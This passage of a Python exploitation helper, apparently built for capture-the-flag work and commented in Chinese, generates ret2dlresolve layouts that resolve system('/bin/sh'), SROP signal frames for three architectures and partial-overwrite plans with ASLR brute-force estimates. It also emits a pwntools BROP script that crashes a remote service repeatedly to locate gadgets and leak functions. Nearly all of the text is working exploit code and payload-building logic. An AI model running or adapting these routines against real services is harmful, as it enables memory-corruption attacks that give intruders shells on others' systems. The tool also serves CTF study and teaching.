            {"slot": "PLT0", "value": hexs(plt_addr), "comment": "push [got+4]; jmp [got+8] → _dl_runtime_resolve"},
            {"slot": "reloc_index", "value": hexs(reloc_index), "comment": "_dl_fixup 用它定位伪造 Elf32_Rel"},
            {"slot": "RET_DUMMY", "value": "0x<ret>", "comment": "system 的返回地址"},
            {"slot": "ARG0", "value": "0x<可写地址>", "comment": "i386 参数走栈：system('/bin/sh') 的 arg0 放这里"},
        ]

    return {
        "arch": arch, "func": func, "write_addr": hexs(addr),
        "anchors": {
            "dynsym": hexs(symtab), "dynstr": hexs(strtab), "jmprel": hexs(jmprel),
            "plt0": hexs(plt_addr), "got_plt": hexs(elf.got_plt),
            "symsz": p["symsz"], "relsz": p["relsz"],
            "reloc_type": p["rel_type"], "shift": p["shift"],
            "source": "elf.dynamic",
        },
        "layout": {
            "pad_before_sym": pad1,
            "pad_before_rel": pad2,
            "sym_addr": hexs(sym_addr), "sym_off_in_blob": pad1,
            "str_addr": hexs(str_addr), "str_off_in_blob": str_addr - addr,
            "rela_addr": hexs(rela_addr), "rel_off_in_blob": rela_addr - addr,
            "blob_size": hexs(blob_end - addr),
            "name_string": func,
        },
        "computed": {
            "reloc_index": reloc_index, "reloc_index_hex": hexs(reloc_index),
            "sym_index": sym_index, "sym_index_hex": hexs(sym_index),
            "st_name": st_name, "st_name_hex": hexs(st_name),
            "st_name_note": "st_name 是相对 DT_STRTAB 的 32 位偏移：伪造串放 .bss 时它必然远大于 strsz，靠 '不做上界校验' 才成立",
            "st_info": hexs((1 << 4) | 2), "st_info_note": "STB_GLOBAL<<4 | STT_FUNC = 0x12",
            "r_offset": hexs(r_offset), "r_info": hexs(r_info),
            "r_info_expr": p["r_info_fmt"],
        },
        "bytes": {
            "sym": sym_bytes.hex(), "str": name_b.hex(), "rel": rel_bytes.hex(),
            "blob_hex": bytes(blob).hex(),
        },
        "chain": chain,
        "warnings": warnings,
        "next": [
            "把 blob 的 hex 从 read 写入地址起整段 send；reloc_index 必须与 blob 里 rela 的实际地址一致",
            "gdb 断点验证：break _dl_fixup，看 reloc_arg 是否等于 0x%x，再看 reloc->r_info 是否 0x%x" % (reloc_index, r_info),
            "若 _dl_fixup 里 abort（`unexpected reloc type`），说明 r_info 的 type 位填错：x86-64 是 7，i386 也是 7 但左移 8",
        ],
    }


# ------------------------------------------------------------------ SROP

def build_srop_frame(arch: str, values: dict) -> dict:
    if arch not in SROP_LAYOUT:
        raise HelperError("--arch 只支持 amd64 / i386 / aarch64，收到: %s" % arch)
    layout = SROP_LAYOUT[arch]
    size = SROP_SIZE[arch]
    frame = bytearray(size)
    merged = dict(SROP_DEFAULT.get(arch, {}))
    merged.update({k: v for k, v in (values or {}).items() if v is not None})

    # amd64 的 cs/gs/fs/ss 打包进 0xB8 一个 qword：cs 最低 16 位，ss 最高 16 位
    if arch == "amd64" and any(k in merged for k in ("cs", "ss", "gs", "fs")):
        cs = merged.get("cs", SROP_DEFAULT["amd64"]["cs"]) & 0xFFFF
        gs = merged.get("gs", 0) & 0xFFFF
        fs = merged.get("fs", 0) & 0xFFFF
        ss = merged.get("ss", SROP_DEFAULT["amd64"]["ss"]) & 0xFFFF
        merged["csgsfs"] = cs | (gs << 16) | (fs << 32) | (ss << 48)

    slots = []
    written = 0
    for name, off, width in layout:
        val = merged.get(name)
        if val is None:
            val = 0
        val &= (1 << (width * 8)) - 1
        frame[off:off + width] = val.to_bytes(width, "little")
        written += 1
        slots.append({"name": name, "offset": hexs(off), "offset_dec": off,
                      "width": width, "value": hexs(val)})

    warnings = []
    rsp = merged.get("rsp") or 0
    if rsp and rsp < 0x10000:
        warnings.append("rsp=0x%x 太小，恢复后立刻会崩：frame 之后要指向真实可写栈" % rsp)
    if arch == "amd64" and merged.get("cs", 0) not in (0x33,):
        warnings.append("cs=%#x 不是 __USER_CS(0x33)：restore_sigcontext 会按段选子判非法" % merged.get("cs", 0))
    if arch == "i386" and merged.get("cs", 0) not in (0x23,):
        warnings.append("i386 cs=%#x 不是 __USER_CS(0x23)" % merged.get("cs", 0))
    if not merged.get("rip") and arch == "amd64":
        warnings.append("rip 为空：frame 恢复后 pc=0，等于白送一次 SIGSEGV")
    if not merged.get("pc") and arch == "aarch64":
        warnings.append("pc 为空：AArch64 恢复后 pc=0")

    raw = bytes(frame)
    return {
        "arch": arch, "size": size, "size_hex": hexs(size), "slots_written": written,
        "rt_sigreturn_nr": RT_SIGRETURN_SYSCALL[arch],
        "slots": slots,
        "frame_hex": raw.hex(),
        "p64_order": [{"offset": hexs(off), "name": name, "value": hexs(merged.get(name, 0) & ((1 << (w * 8)) - 1))}
                      for name, off, w in layout],
        "python": build_frame_python(arch, merged, raw),
        "warnings": warnings,
        "notes": [
            "内核 rt_sigreturn 只从 rsp 指向的位置读帧：frame 必须整段落在 rsp 上（先 read 进栈再 syscall）",
            "amd64 帧 0xF8 字节必须是完整 233+ 项（缺项被读成 0，cs/rip/rsp 任一为 0 立刻 SIGSEGV）",
            "AArch64 帧 0x258 字节，最小可用子集：x0~x2（参数）+ sp + pc + magic=0x1000000",
            "i386 帧 0x50 字节，esi/edi/ebp/esp/ebx/edx/ecx/eax 依次排，eip 在 0x38",
        ],
    }


def build_frame_python(arch: str, merged: dict, raw: bytes) -> str:
    lines = ["# helper 生成的 frame（可直接抄进 exp）",
             "frame = bytes.fromhex(",
             '    "%s"' % raw.hex(),
             ")"]
    if arch == "amd64":
        lines.append("# 槽位: rax@0x90 rip@0xa8 rdi@0x68 rsi@0x70 rdx@0x88 rsp@0xa0 csgsfs@0xb8")
        lines.append("# 发送顺序：先 read(0, rsp_target, 0x10) 让 rax=15 → 再 syscall → 内核从 rsp 读本帧")
    return "\n".join(lines)


# ------------------------------------------------------------------ partial overwrite / BROP

def plan_partial(orig: int, target: int, nbytes: int, word: int = 8) -> dict:
    if nbytes < 1 or nbytes >= word:
        raise HelperError("--bytes 必须在 1..%d 之间（整字覆盖不算 partial），收到 %d" % (word - 1, nbytes))
    mask = (1 << (8 * nbytes)) - 1
    keep = ~mask & ((1 << (8 * word)) - 1)
    prefix = word - nbytes
    # partial 的物理含义：高 (word-N) 字节保持"泄露出来的原值"，只有低 N 字节可写。
    # 所以真正要校验的是：目标的高位是否与已被保留的高位一致——不一致就永远跳不到目标。
    kept_high = orig & keep
    effective = kept_high | (target & mask)
    consistent = (effective == target)
    # 页内偏移固定：低 12 位不受 ASLR 影响，所以 N>=2 时只有页号那几位随机
    page_bits = max(0, 8 * nbytes - 12)
    attempts = 1 << page_bits
    guess = 1.0 / attempts if attempts else 1.0
    notes = []
    if nbytes == 1:
        notes.append("只覆盖 1 字节：只能在同一 256 字节块内跳，高位必须已经对上")
    if not consistent:
        notes.append("目标高位 %s 与原值高位 %s 不一致 → 覆盖低 %d 字节跳不到目标：需要整字覆盖，或先泄露更完整的指针"
                     % (hexs(target & keep), hexs(kept_high), nbytes))
    if nbytes >= 2:
        notes.append("低 12 位是页内偏移（固定），真正随机的是 bit12 以上：%d 次尝试覆盖 %d 位熵" % (attempts, page_bits))
    if attempts > 1:
        notes.append("fork 型服务（xinetd/socat -T）每次 fork 继承同一份 ASLR 布局：爆破只需在本连接内循环，成功率≈1")
    return {
        "orig": hexs(orig), "target": hexs(target), "bytes": nbytes, "word": word,
        "prefix_len": prefix, "keep_mask": hexs(keep), "low_mask": hexs(mask),
        "payload": target.to_bytes(word, "little")[:nbytes].hex(),
        "payload_note": "只发这 %d 字节，前面 %d 字节保持原值（返回地址高字节不动）" % (nbytes, prefix),
        "kept_high": hexs(kept_high),
        "effective": hexs(effective),
        "consistent": consistent,
        "brute": {"attempts": attempts, "page_bits": page_bits, "success_rate": round(guess, 6)},
        "notes": notes,
        "gadget_hint": {
            "amd64": "partial 常配 `leave; ret` 或 `ret` 滑梯：改 2 字节把返回地址挪回 main/循环",
            "i386": "partial 改 1~2 字节即可落回调用点，i386 地址空间小更容易命中",
        },
    }


BROP_TEMPLATE = r'''#!/usr/bin/env python3
# BROP 探测骨架（由 helper.py partial --brop 生成）
# 只给骨架：所有地址必须由"崩溃 vs 不崩溃"的真实探测填进来，脚本不预填任何结果。
from pwn import *
context.log_level = "error"
context.arch = "{arch}"

HOST, PORT = "{host}", {port}
LOCAL = {local}
BIN = "{bin_path}"
PAD = {pad}                      # 溢出到返回地址的偏移（cyclic 实测）

def conn():
    return process(BIN) if LOCAL else remote(HOST, PORT)

def alive(p, timeout=0.4):
    """返回 True 表示进程/连接还活着（探测点没把服务打死）。"""
    try:
        data = p.recv(timeout=timeout)
        return True
    except EOFError:
        return False

def probe(addr, extra=b"", wait=0.4):
    """往返回地址塞 addr：不崩 = 有戏；崩/EOF = 该地址不可执行或不是 stop gadget。"""
    p = conn()
    payload = b"A" * PAD + p64(addr) + extra
    p.send(payload)
    ok = alive(p, wait)
    p.close()
    return ok

STOP_CANDIDATES = []
for addr in range({text_start}, {text_end}, 1):
    if probe(addr):
        STOP_CANDIDATES.append(addr)
        print("[stop] %#x 存活（可能是 stop gadget / 正常退出路径）" % addr)
        if len(STOP_CANDIDATES) >= 3:
            break

# 有了 stop gadget 之后：以它为"回显探针"，扫 PLT（每个 0x10 一项）找 put/printf 型调用
# 判据：probe(plt_entry, b"%p.%p\\n") 能拿回带 0x 的输出 → 该 PLT 项可当泄露器
# 再扫 .text 里的 `pop rdi; ret`（0x5f 0xc3）等你需要的 gadget，命中判定同上（崩=不是）
PLT_BASE, PLT_END = {plt_start}, {plt_end}
LEAKERS = []
for i in range((PLT_END - PLT_BASE) // 0x10):
    a = PLT_BASE + 0x10 * (i + 1)
    if probe(a):
        LEAKERS.append(a)
        print("[plt] %#x 未崩，候选泄露器" % a)

print("[summary] stop=%s leakers=%s" % ([hex(x) for x in STOP_CANDIDATES], [hex(x) for x in LEAKERS]))
# 上面两行的输出必须贴进 artifacts/brop-scan.txt，再写第二轮脚本读真实地址：
#   1) 用 leaker 泄露 GOT 里 read/puts 的运行时地址 → 算 libc 基址
#   2) 用 stop gadget + 偏移推进找 `pop rdi; ret`，然后 ret2libc
'''


def brop_template(arch: str, host: str, port: int, local: bool, bin_path: str, pad: int,
                  text_start: int, text_end: int, plt_start: int, plt_end: int) -> str:
    if pad <= 0:
        raise HelperError("--brop 需要 --pad（cyclic 实测的返回地址偏移）")
    if text_end <= text_start:
        raise HelperError("--text-start/--text-end 区间非法")
    return BROP_TEMPLATE.format(arch=arch, host=host, port=port, local=str(bool(local)),
                                bin_path=bin_path, pad=pad,
                                text_start=hexs(text_start), text_end=hexs(text_end),
                                plt_start=hexs(plt_start), plt_end=hexs(plt_end))


# ------------------------------------------------------------------ 渲染

def render_elfinfo(r: dict) -> None:
    e = r["elf"]
    print("file    : %s" % e["file"])
    print("elf     : ELF%d %s %s type=%s entry=%s  sections=%d phdrs=%d"
          % (e["bits"], e["machine"], e["endian"], e["type"], e["entry"], e["shnum"], e["phnum"]))
    a = r["anchors"]
    print("dynsym  : %s (syment=%d)   dynstr=%s strsz=%d"
          % (a["dynsym"], a["syment"], a["dynstr"], a["strsz"]))
    print("jmprel  : %s  pltrelsz=%d  pltrel=%s  got.plt=%s"
          % (a["jmprel"], a["pltrelsz"], a["pltrel"], a["got_plt"]))
    print("plt     : plt0=%s stride=%s size=%s" % (a["plt0"], a["plt_stride"], a["plt_size"]))
    print("syms    :")
    for s in r["symbols"]:
        if not s["name"] or s["name"] == "<index0>":
            continue
        print("  [%2d] st_name=%-5d %-22s st_info=%s(%s/%s) st_value=%-8s plt=%-8s got=%s"
              % (s["index"], s["st_name"], s["name"][:22], s["st_info"], s["bind"],
                 s["type"], s["st_value"], s["plt_stub"] or "-", s["got_slot"] or "-"))
    print("writable:")
    for w in r["writable"]:
        print("  %s - %s  size=%s  %s" % (w["start"], w["end"], w["size"], ",".join(w["sections"])))
    for n in r["notes"]:
        print("note    : %s" % n)


def render_dlresolve(r: dict) -> None:
    a = r["anchors"]
    L = r["layout"]
    c = r["computed"]
    print("ret2dlresolve [%s] func=%s write_addr=%s" % (r["arch"], r["func"], r["write_addr"]))
    print("anchor  : dynsym=%s dynstr=%s jmprel=%s plt0=%s got.plt=%s"
          % (a["dynsym"], a["dynstr"], a["jmprel"], a["plt0"], a["got_plt"]))
    print("layout  : pad_sym=%d pad_rel=%d blob=%s bytes" % (L["pad_before_sym"], L["pad_before_rel"], L["blob_size"]))
    print("  sym   @ %s (+%#x in blob)  st_name=%s st_info=%s"
          % (L["sym_addr"], L["sym_off_in_blob"], c["st_name"], c["st_info"]))
    print("  str   @ %s (+%#x) = %r" % (L["str_addr"], L["str_off_in_blob"], L["name_string"]))
    print("  rela  @ %s (+%#x)  r_offset=%s r_info=%s"
          % (L["rela_addr"], L["rel_off_in_blob"], c["r_offset"], c["r_info"]))
    print("index   : sym_index=%d (0x%x)   reloc_index=%d (0x%x)"
          % (c["sym_index"], c["sym_index"], c["reloc_index"], c["reloc_index"]))
    print("bytes   : sym=%s" % r["bytes"]["sym"])
    print("          str=%s" % r["bytes"]["str"])
    print("          rel=%s" % r["bytes"]["rel"])
    print("chain   :")
    for step in r["chain"]:
        print("  %-11s %-12s %s" % (step["slot"], step["value"], step["comment"]))
    print("blob    : %s" % r["bytes"]["blob_hex"])
    for w in r["warnings"]:
        print("warn    : %s" % w)
    for n in r["next"]:
        print("next    : %s" % n)


def render_srop(r: dict) -> None:
    print("srop [%s] frame=%d bytes  内核 rt_sigreturn nr=%d" % (r["arch"], r["size"], r["rt_sigreturn_nr"]))
    for s in r["slots"]:
        if s["value"] in ("0x0",) and s["name"] not in ("csgsfs",):
            continue
        print("  %-20s off=%s width=%d = %s" % (s["name"], s["offset"], s["width"], s["value"]))
    print("frame_hex:")
    hx = r["frame_hex"]
    for i in range(0, len(hx), 64):
        print("  %s" % hx[i:i + 64])
    print(r["python"])
    for w in r["warnings"]:
        print("warn    : %s" % w)
    for n in r["notes"]:
        print("note    : %s" % n)


def render_partial(r: dict) -> None:
    print("partial overwrite: orig=%s target=%s bytes=%d word=%d"
          % (r["orig"], r["target"], r["bytes"], r["word"]))
    print("prefix  : 保留 %d 字节，覆盖低 %d 字节 → payload=%s"
          % (r["prefix_len"], r["bytes"], r["payload"]))
    print("mask    : keep=%s low=%s  保留高位=%s 实际落点=%s 可达=%s"
          % (r["keep_mask"], r["low_mask"], r["kept_high"], r["effective"], r["consistent"]))
    b = r["brute"]
    print("brute   : %d 次（页号 %d 位），单次成功率≈%.4f" % (b["attempts"], b["page_bits"], b["success_rate"]))
    for n in r["notes"]:
        print("note    : %s" % n)


# ------------------------------------------------------------------ selftest

def _synthetic_elf64() -> bytes:
    """构造一个最小 ELF64（1 个 .text 节 + 能走通的头），用来在 selftest 里验解析器。"""
    body = bytearray(0x240)
    body[0:4] = b"\x7fELF"
    body[4] = 2          # ELFCLASS64
    body[5] = 1          # little
    body[6] = 1
    struct.pack_into("<HHI", body, 16, 2, 0x3E, 1)     # EXEC, x86-64
    struct.pack_into("<Q", body, 24, 0x401000)          # entry
    struct.pack_into("<Q", body, 40, 0x100)             # e_shoff
    struct.pack_into("<HHHHH", body, 52, 64, 56, 0, 64, 3)  # ehsize/phentsize/phnum/shentsize/shnum
    struct.pack_into("<H", body, 62, 2)                 # shstrndx
    # 节 0：NULL（全 0）
    # 节 1：.text（name 偏移 1 指向 shstrtab 里的 ".text"）
    base = 0x100 + 64
    struct.pack_into("<IIQQQQIIQQ", body, base + 0, 1, 1, 0x6, 0x401000, 0x1000, 0x20, 0, 0, 16, 0)
    shstr = b"\x00.text\x00.shstrtab\x00"
    body[0x1C0:0x1C0 + len(shstr)] = shstr
    # 节 2：.shstrtab（name 偏移 7）
    struct.pack_into("<IIQQQQIIQQ", body, base + 64, 7, 3, 0, 0, 0x1C0, len(shstr), 0, 0, 1, 0)
    return bytes(body)


def run_selftest() -> dict:
    checks = []

    def ck(name, ok, detail=""):
        checks.append({"name": name, "ok": bool(ok), "detail": detail})

    # 1) 结构体尺寸（ret2dlresolve 全靠这三个数）
    ck("Elf64_Sym=24", DL_PARAMS["amd64"]["symsz"] == 24 and len(struct.pack("<IBBHQQ", 0, 0, 0, 0, 0, 0)) == 24)
    ck("Elf64_Rela=24", len(struct.pack("<QQq", 0, 0, 0)) == 24)
    ck("Elf32_Sym=16", len(struct.pack("<IIIBBH", 0, 0, 0, 0, 0, 0)) == 16)
    ck("Elf32_Rel=8", len(struct.pack("<II", 0, 0)) == 8)

    # 2) r_info 表达式
    ck("r_info amd64", ((5 << 32) | 7) == 0x500000007)
    ck("r_info i386", ((5 << 8) | 7) == 0x507)

    # 3) 偏移对齐求解（合成锚点）
    symtab, jmprel = 0x4003B8, 0x400610
    p = DL_PARAMS["amd64"]
    addr = 0x404100
    found = None
    for pad1 in range(0, 0x800):
        sym = addr + pad1
        if (sym - symtab) % p["symsz"]:
            continue
        rel = sym + p["symsz"] + 7          # "system\0" = 7 字节
        for pad2 in range(0, p["relsz"]):
            r = rel + pad2
            if (r - jmprel) % p["relsz"] == 0:
                found = (sym, r, (sym - symtab) // p["symsz"], (r - jmprel) // p["relsz"])
                break
        if found:
            break
    ok = bool(found) and (found[0] - symtab) % 24 == 0 and (found[1] - jmprel) % 24 == 0
    ck("dlresolve 对齐解析", ok, "sym=%s rela=%s idx=%s/%s" % (found if found else "None"))

    # 4) st_name 计算（伪造串在 .bss，偏移必然远超 strsz）
    strtab = 0x4004D8
    st_name = 0x404120 - strtab
    ck("st_name 正向偏移", st_name == 0x3C48 and st_name < 0x7FFFFFFF, hexs(st_name))

    # 5) SROP 槽位：rax/rip/rsp 落点必须与内核读取位置一致
    frame = build_srop_frame("amd64", {"rax": 59, "rdi": 0x404028, "rsi": 0, "rdx": 0,
                                       "rip": 0x40115A, "rsp": 0x404300})
    raw = bytes.fromhex(frame["frame_hex"])
    ck("frame 长度 0xF8", len(raw) == 0xF8, str(len(raw)))
    ck("rip@0xa8", struct.unpack_from("<Q", raw, 0xA8)[0] == 0x40115A)
    ck("rax@0x90", struct.unpack_from("<Q", raw, 0x90)[0] == 59)
    ck("rdi@0x68", struct.unpack_from("<Q", raw, 0x68)[0] == 0x404028)
    ck("rsp@0xa0", struct.unpack_from("<Q", raw, 0xA0)[0] == 0x404300)
    ck("csgsfs 打包", struct.unpack_from("<Q", raw, 0xB8)[0] == (0x33 | (0x2B << 48)),
       hexs(struct.unpack_from("<Q", raw, 0xB8)[0]))
    ck("eflags 默认 0x202", struct.unpack_from("<Q", raw, 0xB0)[0] == 0x202)

    # 6) i386 / aarch64 帧尺寸与关键槽
    f32 = build_srop_frame("i386", {"eax": 11, "eip": 0x8049000, "esp": 0x804B000})
    r32 = bytes.fromhex(f32["frame_hex"])
    ck("i386 frame=0x50", len(r32) == 0x50, str(len(r32)))
    ck("i386 eip@0x38", struct.unpack_from("<I", r32, 0x38)[0] == 0x8049000)
    fa = build_srop_frame("aarch64", {"x0": 1, "x1": 2, "pc": 0x400800, "sp": 0x400000})
    ra = bytes.fromhex(fa["frame_hex"])
    ck("aarch64 frame=0x258", len(ra) == 0x258, str(len(ra)))
    ck("aarch64 pc@0x238", struct.unpack_from("<Q", ra, 0x238)[0] == 0x400800)
    ck("aarch64 magic", struct.unpack_from("<Q", ra, 0x250)[0] == 0x1000000)

    # 7) partial overwrite 数学
    pr = plan_partial(0x555555556A20, 0x555555556B30, 2)
    ck("partial prefix=6", pr["prefix_len"] == 6)
    ck("partial payload=0x6b30", pr["payload"] == "306b", pr["payload"])
    ck("partial 高位一致才算可达", pr["consistent"] is True, pr["effective"])
    ck("partial 高位不一致被识破",
       plan_partial(0x555555556A20, 0x556655556B30, 2)["consistent"] is False)
    pr2 = plan_partial(0x555555556A20, 0x555555556A25, 1)
    ck("partial 1 字节一致", pr2["consistent"] is True)
    ck("partial 2 字节爆破 16 次", plan_partial(0x7F0000000000, 0x7F0000000000, 2)["brute"]["attempts"] == 16)

    # 8) 解析器：合成 ELF + 真实夹具（夹具不存在就跳过，不失败）
    try:
        e = Elf(_synthetic_elf64(), "<synthetic>")
        ck("合成 ELF: sections=3", e.e_shnum == 3, str(e.e_shnum))
        ck("合成 ELF: .text 地址", (e.section(".text") or {}).get("addr") == 0x401000)
        ck("合成 ELF: entry", e.e_entry == 0x401000)
    except HelperError as exc:
        ck("合成 ELF 解析", False, str(exc))

    fixture = r"G:\Handler\temp\_pwn-spec\fixtures\vuln"
    try:
        data = load_binary(fixture)
        fe = Elf(data, fixture)
        syms = {s["name"]: s for s in fe.dynsyms()}
        ck("夹具 vuln: read 符号存在", "read" in syms)
        ck("夹具 vuln: plt0=0x401020", fe.plt_base[0] == 0x401020, hexs(fe.plt_base[0]))
        relocs = fe.plt_relocs()
        ck("夹具 vuln: .rela.plt 8 项", len(relocs) == 8, str(len(relocs)))
        read_rel = [r for r in relocs if syms.get("read") and r["sym_index"] == syms["read"]["index"]]
        ck("夹具 vuln: read@plt=0x401060", bool(read_rel) and read_rel[0]["plt_stub"] == 0x401060,
           hexs(read_rel[0]["plt_stub"]) if read_rel else "None")
        wr = fe.writable_regions()
        ck("夹具 vuln: 可写区含 0x404000", any(r["start"] <= 0x404000 < r["end"] for r in wr),
           str([hexs(r["start"]) for r in wr]))
    except HelperError as exc:
        ck("夹具可读（缺则跳过）", True, "skip: %s" % exc)

    failed = sum(1 for c in checks if not c["ok"])
    return {"checks": checks, "failed": failed, "total": len(checks)}


# ------------------------------------------------------------------ CLI

def emit_json(obj) -> None:
    print(json.dumps(obj, ensure_ascii=False, indent=2))


def cmd_elfinfo(ns) -> int:
    elf = Elf(load_binary(ns.elf), ns.elf)
    r = elf_summary(elf)
    if ns.json:
        emit_json(r)
        return 0
    render_elfinfo(r)
    return 0


def cmd_dlresolve(ns) -> int:
    elf = Elf(load_binary(ns.elf), ns.elf)
    arch = (ns.arch or "amd64").lower()
    if arch not in DL_PARAMS:
        raise HelperError("--arch 只支持 amd64 / i386，收到: %s" % ns.arch)
    r = plan_dlresolve(elf, ns.func_name, ns.addr, arch)
    if ns.json:
        emit_json(r)
        return 0
    render_dlresolve(r)
    return 1 if r["warnings"] else 0


def cmd_srop(ns) -> int:
    arch = (ns.arch or "amd64").lower()
    values = {
        "rax": ns.rax, "rdi": ns.rdi, "rsi": ns.rsi, "rdx": ns.rdx, "rip": ns.rip,
        "rsp": ns.rsp, "rbx": ns.rbx, "rcx": ns.rcx, "rbp": ns.rbp, "eflags": ns.eflags,
        "cs": ns.cs, "ss": ns.ss, "gs": ns.gs, "fs": ns.fs,
        "x0": ns.x0, "x1": ns.x1, "x2": ns.x2, "pc": ns.pc, "sp": ns.sp,
    }
    for extra in (ns.set or []):
        if "=" not in extra:
            raise HelperError("--set 需要 NAME=VALUE 形式，收到: %s" % extra)
        k, v = extra.split("=", 1)
        try:
            values[k.strip()] = int(v.strip(), 0)
        except ValueError:
            raise HelperError("--set %s 的值不是整数: %s" % (k, v))
    r = build_srop_frame(arch, values)
    if ns.out:
        body = ["# %s rt_sigreturn frame (%d bytes)" % (arch, r["size"]),
                "# slots: " + ", ".join("%s@%s" % (s["name"], s["offset"]) for s in r["slots"]),
                r["frame_hex"]]
        with open(ns.out, "w", encoding="utf-8", newline="\n") as fh:
            fh.write("\n".join(body) + "\n")
        r["written"] = ns.out
    if ns.json:
        emit_json(r)
        return 0
    render_srop(r)
    if ns.out:
        print("written : %s (文本，纯 hex)" % ns.out)
    return 1 if r["warnings"] else 0


def cmd_partial(ns) -> int:
    r = plan_partial(ns.orig, ns.target, ns.bytes, 8 if (ns.bits or 64) == 64 else 4)
    if ns.brop:
        text = brop_template(ns.arch or "amd64", ns.host or "127.0.0.1", ns.port or 9999,
                             ns.brop_local, ns.bin or "./chall", ns.pad or 0,
                             ns.text_start, ns.text_end, ns.plt_start, ns.plt_end)
        r["brop_template"] = text
        if ns.out:
            with open(ns.out, "w", encoding="utf-8", newline="\n") as fh:
                fh.write(text)
            r["written"] = ns.out
    if ns.json:
        emit_json(r)
        return 0 if r["consistent"] else 1
    render_partial(r)
    if ns.brop:
        if r.get("written"):
            print("brop    : 模板 → %s（地址必须实测填入）" % r["written"])
        else:
            print("brop    : 加 --out 落盘；下面是模板\n")
            print(r["brop_template"])
    return 0 if r["consistent"] else 1


def cmd_selftest(ns) -> int:
    r = run_selftest()
    if ns.json:
        emit_json(r)
        return 0 if r["failed"] == 0 else 1
    for c in r["checks"]:
        print("[%s] %-28s %s" % ("ok " if c["ok"] else "FAIL", c["name"], c["detail"]))
    print("total=%d failed=%d" % (r["total"], r["failed"]))
    return 0 if r["failed"] == 0 else 1


def build_parser() -> argparse.ArgumentParser:
    ap = argparse.ArgumentParser(
        prog="helper.py",
        description="pwn-srop-dlresolve-advanced：SROP frame / ret2dlresolve 布局 / partial overwrite / BROP 模板",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="示例:\n"
               "  helper.py elfinfo --elf ./vuln --json\n"
               "  helper.py dlresolve --elf ./vuln --func system --addr 0x404100 --arch amd64\n"
               "  helper.py srop --arch amd64 --rax 59 --rip 0x40115a --rsp 0x404300 --out frame.txt\n"
               "  helper.py partial --orig 0x555555556a20 --target 0x555555556a30 --bytes 1")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("elfinfo", help="ELF 节表/动态段/dynsym/PLT 桩/可写区取证")
    p.add_argument("--elf", required=True)
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_elfinfo)

    p = sub.add_parser("dlresolve", help="求解 ret2dlresolve 三段伪造布局与 p64 拼接顺序")
    p.add_argument("--elf", required=True)
    p.add_argument("--func", dest="func_name", required=True, help="目标函数名，如 system")
    p.add_argument("--addr", required=True, type=lambda s: int(s, 0), help="read 写入的可写地址")
    p.add_argument("--arch", default="amd64", choices=["amd64", "i386"])
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_dlresolve)

    p = sub.add_parser("srop", help="生成 rt_sigreturn frame（amd64 0xF8 / i386 0x50 / aarch64 0x258）")
    p.add_argument("--arch", default="amd64", choices=["amd64", "i386", "aarch64"])
    for name in ("rax", "rdi", "rsi", "rdx", "rip", "rsp", "rbx", "rcx", "rbp",
                 "eflags", "cs", "ss", "gs", "fs", "x0", "x1", "x2", "pc", "sp"):
        p.add_argument("--" + name, type=lambda s: int(s, 0), default=None)
    p.add_argument("--set", action="append", metavar="NAME=VAL", default=None,
                   help="任意槽位覆盖，如 --set r8=0x1")
    p.add_argument("--out", default=None, help="文本落盘（hex 一行，不产生二进制）")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_srop)

    p = sub.add_parser("partial", help="部分覆盖计算 + BROP 探测骨架生成")
    p.add_argument("--orig", required=True, type=lambda s: int(s, 0))
    p.add_argument("--target", required=True, type=lambda s: int(s, 0))
    p.add_argument("--bytes", type=int, default=2)
    p.add_argument("--bits", type=int, default=64, choices=[32, 64])
    p.add_argument("--arch", default="amd64", choices=["amd64", "i386", "aarch64"])
    p.add_argument("--brop", action="store_true", help="生成 BROP 崩溃/不崩溃探测骨架")
    p.add_argument("--host", default=None)
    p.add_argument("--port", type=int, default=None)
    p.add_argument("--bin", default=None)
    p.add_argument("--pad", type=int, default=None, help="cyclic 实测的溢出偏移")
    p.add_argument("--text-start", type=lambda s: int(s, 0), default=int("0x400000", 0))
    p.add_argument("--text-end", type=lambda s: int(s, 0), default=int("0x401000", 0))
    p.add_argument("--plt-start", type=lambda s: int(s, 0), default=int("0x400000", 0))
    p.add_argument("--plt-end", type=lambda s: int(s, 0), default=int("0x400400", 0))
    p.add_argument("--brop-local", action="store_true", help="模板里用 process() 而不是 remote()")
    p.add_argument("--out", default=None)
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_partial)

    p = sub.add_parser("selftest", help="纯内存断言自检")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_selftest)
    return ap


def main(argv=None) -> int:
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(errors="replace")
        except (AttributeError, ValueError):
            pass
    ns = build_parser().parse_args(argv)
    try:
        return ns.func(ns)
    except HelperError as exc:
        print("[错误] %s" % exc, file=sys.stderr)
        return 2


if __name__ == "__main__":
    sys.exit(main())
